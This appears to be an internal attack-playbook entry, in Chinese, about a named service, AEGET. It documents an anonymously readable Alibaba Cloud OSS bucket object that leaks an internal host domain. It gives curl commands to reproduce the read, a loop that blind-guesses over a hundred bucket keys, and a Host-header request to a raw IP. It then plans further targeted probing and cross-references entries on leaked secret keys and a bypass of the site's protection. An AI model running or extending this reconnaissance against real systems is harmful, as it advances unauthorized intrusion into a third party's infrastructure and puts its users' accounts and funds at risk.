# AEGET 阿里云 OSS 杭州区桶：线路配置匿名可读 / release 发布面已证否

## 一、结论

AEGET 在阿里云杭州区有一个**标准桶**（`aeget.oss-cn-hangzhou.aliyuncs.com`，注意不是同族的 `oss-accelerate` 桶），其 `line/line-url` 对象对未认证请求开放读取：

| 项 | 值 |
|---|---|
| 请求 | `GET /line/line-url` |
| 结果 | HTTP/1.1 200 OK |
| Server | AliyunOSS |
| Content-Length | 199 |
| Content-Type | application/octet-stream |
| ETag | `"0E868AD7427490A3EFE9DEDA0823B7F7"` |
| 凭据 | 无需任何 AK / Signature / Cookie |

响应正文：

```json
{"code":0,"data":[{"csUrl":"","en":"line3","financialUrl":"",
  "isDel":false,
  "lineUrl":"https://aeget.linkdevnetwork.com",
  "otcUrl":"https://aeget.linkdevnetwork.com/otc",
  "zh":"aeget"}],"msg":"success"}
```

即：泄露了内部线路 / 品牌宿主域名 `aeget.linkdevnetwork.com`（该 host 是 AEGET 的 dev 部署入口，本库另有该 host 上 `/uc/u/apiUser/list` 回显可逆 base64 密钥的条目）。

## 二、同桶的否定结论（重要，别重复投入）

| 测试 | 结果 |
|---|---|
| `GET /release/app/conf` | 404 `NoSuchKey` |
| `release/line-url-1..20`、`release/conf.json`、`release/version`、`release/gray`、`release/switch`、`release/android/latest`、`release/ios/latest` 等共 **117 个键** | 全部 404 `NoSuchKey` |
| `GET /?prefix=release/&delimiter=/` | 403 `AccessDenied`（EC `0003-00000905`） |
| `acl` / `location` / `stat` / `website` / `cors` / `logging` / `versions` | 全部 403 `AccessDenied` |

结论：**该桶没有 release 发布面**，也不可列举、不可读桶属性。真正的发布树在 xexfiles S3：

```
GET /pro/p/app/conf  (Host: aeget.com)  → 200 / 3672B
android_google_download = https://xexfiles.s3-accelerate.amazonaws.com/release/android/ga6.0.apk
HEAD 该 APK → 200 / Content-Length: 16212034
```

所以本次命中属**线路配置面信息暴露**，未拿到 AK / DB / 钱包配置。

## 三、前置条件

- 能上公网，目标 bucket 位于 `oss-cn-hangzhou`；
- 对象 ACL 为公共读（否则 403）；
- 本机若有按 Host 分流的 HTTP 代理，必须 `--noproxy '*'`，否则结果不可信。

## 四、复现步骤

### 1) 匿名读取线路配置

```bash
BUCKET=aeget
REGION=oss-cn-hangzhou
curl -sS --noproxy '*' -D- \
  "https://$BUCKET.$REGION.aliyuncs.com/line/line-url"
```

判据：200 + `Server: AliyunOSS` + body 含 `"lineUrl"` / `"otcUrl"`。

### 2) 判定桶是否可列举

```bash
curl -sS --noproxy '*' -D- \
  "https://$BUCKET.$REGION.aliyuncs.com/?prefix=release/&delimiter=/"
```

本目标：403 `AccessDenied`（`<Code>AccessDenied</Code><Message>The bucket you access does not belong to you.</Message><EC>0003-00000905</EC>`）。
含义：桶存在但不可列举 → 只能按已知键名盲试。

### 3) 发布面 / 敏感键批量盲试

```bash
B="https://aeget.oss-cn-hangzhou.aliyuncs.com"
for k in release/app/conf release/conf.json release/version release/gray \
         release/switch release/android/latest release/ios/latest \
         $(seq -f 'release/line-url-%g' 1 20); do
  printf '%-26s %s\n' "$k" \
    "$(curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}' "$B/$k")"
done
```

本目标全部 `404 0`（`NoSuchKey`）。

### 4) 交叉对照发布包真实位置

```bash
curl -sS -k --noproxy '*' -H 'Host: aeget.com' \
  "https://47.237.193.252/pro/p/app/conf" | grep -o 'https://[^"]*ga6.0.apk'
curl -sSI --noproxy '*' \
  "https://xexfiles.s3-accelerate.amazonaws.com/release/android/ga6.0.apk" \
  | grep -i content-length
# → 200 / 16212034
```

## 五、判据表 / 常见失败原因

| 现象 | 含义 | 处置 |
|---|---|---|
| 200 + 业务 JSON | 匿名读成立 | 记录对象内容，评估是否含 AK/DB/内网地址 |
| 404 `NoSuchKey` | 桶通、键不存在 | 换键名；不要据此判定桶不可读 |
| 403 `AccessDenied` | ACL 收紧或该键不开放 | 换对象/换桶；列举类 403 是常态 |
| 403 + `belong to you` | 匿名 ListObjects 被拒 | 只能盲试键名 |
| 本地代理下全 200 | 代理按 Host 分流造假 | 必须 `--noproxy '*'` 复核 |
| `oss-cn-<region>` 404 域名不合法 | 桶不在该 region | 桶名与 region 必须配对，`oss-accelerate` 与标准域名也不同 |

## 六、价值与后续

- 直接价值：泄露内部线路宿主 `aeget.linkdevnetwork.com`，可作为同生产后端的**新入口**做定向探测（证书 SAN、`/pro/p/app/conf` sha256 指纹、CT 日志、`/futures/fapi/market/v1/public/time` 探活）。
- 该域名解析到 `16.163.16.230`（AWS ELB），本机 443 当时超时 → 需要换出口或从其他面（DNS/CT/备用域）继续。
- 与该 bucket 相邻的 `oss-accelerate` 桶是另一条独立路线（泄露 sslip.io 直连源站 IP，见同族条目），**两个桶要分别试**。

## 七、同族条目

- `aeget-oss-line-config-origin-ip-direct-443-fljs-bypass`：`aeashfjhfkdlf.oss-accelerate.aliyuncs.com` 的 `line/line-url-bak` / `line-url-1` → sslip.io 源站 IP 直连绕 fl_js（机制不同，结论互补）。
- `aeget-uc-u-apiuser-list-secretkey-reversible-base64`：本条泄露的 `aeget.linkdevnetwork.com` 上的明文密钥面。
- `aeget-public-api-cors-any-origin-credentials`：同一产品的 CORS 任意 Origin 反射。
